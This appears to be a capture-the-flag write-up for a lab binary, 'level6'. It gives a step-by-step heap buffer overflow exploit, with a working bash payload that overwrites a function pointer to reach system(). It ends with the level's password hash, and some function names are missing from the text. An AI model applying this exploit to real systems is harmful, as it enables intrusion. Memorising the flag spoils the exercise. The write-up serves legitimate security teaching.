# Intro

This guide describes the process used to exploit a heap-based buffer overflow vulnerability in the level6 executable. The vulnerability allows an attacker to overwrite critical control data stored on the heap due to unsafe usage of strcpy().

The objective is to overwrite a function pointer allocated on the heap so that it points to an alternative function , ultimately triggering execution of system().

# Exploit

The level6 binary contains a heap overflow vulnerability caused by copying user-supplied command-line arguments directly into a fixed-size heap buffer without validating the input length.

Because the data buffer and a structure containing a function pointer are allocated sequentially on the heap, it is possible to:

* Fill the designated data buffer to its capacity

* Overflow past the boundary of the allocated chunk

* Corrupt the adjacent function pointer to hijack the control flow

## Type of Exploit

Heap-Based Buffer Overflow

The vulnerability occurs because malloc reserves a static space on the heap, but strcpy does not respect boundaries when copying data:

```C
strcpy(d->name, argv[1]);
```

Instead of a secure bounded implementation such as:

```C
strncpy(d->name, argv[1], sizeof(d->name) - 1);
```

When two blocks of memory are allocated consecutively on the heap, an unconstrained write to the first block spills directly into the metadata and contents of the second block. This allows an attacker to alter data variables, object headers, or—as seen here—function pointers `(void (*fp)())`.

# Step by step

## Step 0 – Execute the Binary with Random Input

The executable should first be tested using regular or slightly longer input strings to observe its expected default behavior.

```bash
./level6 normal_input
```

When the program executes normally, it allocates memory, assigns a default routine to its inner function pointer (pointing to function ), copies the input, and runs the pointer safely.

## Step 1 – Identify the Heap Overflow Vulnerability

Look at the disassembly to identify how heap space is laid out and where the copy operation occurs.

```bash
objdump -d level6
```

In the disassembly of main we find:

```bash
8048485:	c7 04 24 40 00 00 00 	movl   $0x40,(%esp)
804848c:	e8 bf fe ff ff       	call   8048350 [malloc@plt](mailto:malloc@plt)
...
8048495:	c7 04 24 04 00 00 00 	movl   $0x4,(%esp)
804849c:	e8 af fe ff ff       	call   8048350 [malloc@plt](mailto:malloc@plt)
...
80484c5:	e8 76 fe ff ff       	call   8048340 [strcpy@plt](mailto:strcpy@plt)
```

The binary allocates 64 bytes (0x40) for a data buffer followed immediately by 4 bytes (0x4) for a function pointer structure. The subsequent unconstrained strcpy provides the mechanism to breach the 64-byte boundary.

## Step 2 – Identify Target Address and Value

Look at the disassembly to find the entry point of the function containing the administrative payload or system call.

```bash
objdump -d level6
```

In the disassembly of function we find:

```bash
08048454 :
8048454:	55                   	push   %ebp
8048455:	89 e5                	mov    %esp,%ebp
...
8048461:	e8 0a ff ff ff       	call   8048370 [system@plt](mailto:system@plt)
```

Target Memory Address

From the block header, the target function  that executes the required system utility begins at:

```text
0x08048454
```

Required Value

To hijack control flow when the binary invokes the function pointer `call *%eax`, the active reference address must be overwritten with this exact value in its little-endian representation:

```text
\x54\x84\x04\x08
```

## Step 3 – Determine Buffer Distance

The exact distance between the start of the user-controlled buffer and the target function pointer must be calculated. While the requested allocation size is 64 bytes, heap managers typically include chunk metadata and alignment padding.

The payload reveals the necessary offset required to hit the target structure is `72 bytes`.

Why the offset is 72: Although `malloc(0x40)` requests exactly 64 bytes of space, the underlying heap allocator structures chunks in multiples of 8 or 16 bytes to align memory lines and includes an overhead header. Testing confirms that 72 characters of padding are required to bridge the gap completely, meaning the 73rd byte begins overwriting the target function pointer directly.

## Step 4 – Analyze Write Strategy

Unlike a format string attack which selectively writes bits using text length counters, a heap overflow relies on continuous stream corruption. We must construct a linear string that fills the original buffer, passes over any padding or alignment chunks safely, and ends exactly where the function pointer resides.

Because the program executes the pointer immediately after the copy sequence, a single payload containing the raw padding data and the targeted address is sufficient.

### Value Breakdown

| Segment | Payload Content | Purpose | Size |
|---|---|---|---|
| Padding | 0123456789... | Fills the buffer and chunk alignment gap | 72 bytes |
| Target Function | \x54\x84\x04\x08 | Overwrites the existing function address | 4 bytes |

## Step 5 – Address Layout

The target address must match the memory layout requirements of the local x86 32-bit architecture.

```text
\x54\x84\x04\x08
```

This maps to:

* Least significant byte (0x54) at the lower offset

* Most significant byte (0x08) at the higher offset

* This directly aligns with the call *%eax instruction that evaluates the corrupted memory address space.

## Step 6 – Calculate Padding

The exact structural footprint required to hit the targeted space corresponds directly to the verified offset:

* Required padding size = 72 bytes

* Target address length = 4 bytes

The padding can consist of any alphanumeric values or placeholder bytes, provided they do not contain null bytes `(\x00)`, which would prematurely terminate the string operation in strcpy.

```text
012345678901234567890123456789012345678901234567890123456789012345678901
```

## Step 7 – Construct Payload

The complete attack input maps out our parameters linearly. The padding text handles the displacement, forcing the final four bytes to sit directly over the target memory slot on the heap.

| Component | Purpose | Size |
|---|---|---|
| '0123456789...' | Fills the 64-byte buffer and any heap manager padding | 72 bytes |
| \x54\x84\x04\x08 | Overwrites adjacent target function pointer with address of  | 4 bytes |

### Final payload structure:

In Bash, prefixing a string with a dollar sign `($'...')` enables ANSI-C quoting. Without the dollar sign, standard single quotes treat everything as literal text, passing `\x54` as four separate characters. The `$` tells the shell to translate those hexadecimal escape sequences `(\xHH)` into raw binary bytes before executing the program. This allows you to inject non-printable memory addresses and raw bytes directly into the command-line arguments.

```bash
./level6 $'012345678901234567890123456789012345678901234567890123456789012345678901\x54\x84\x04\x08'
```

## Step 8 – Execute Exploit

Run the final payload inside the terminal shell context to alter the application's runtime variables and force the alternative function invocation:

```bash
./level6 $'012345678901234567890123456789012345678901234567890123456789012345678901\x54\x84\x04\x08'
```
The code redirects execution into , executing the built-in system macro command.

# Pass

```text
f73dcb7a06f60e3ccc608990b0a046359d42a1a0489ffeefd0d9cb2d7c9cb82d
```
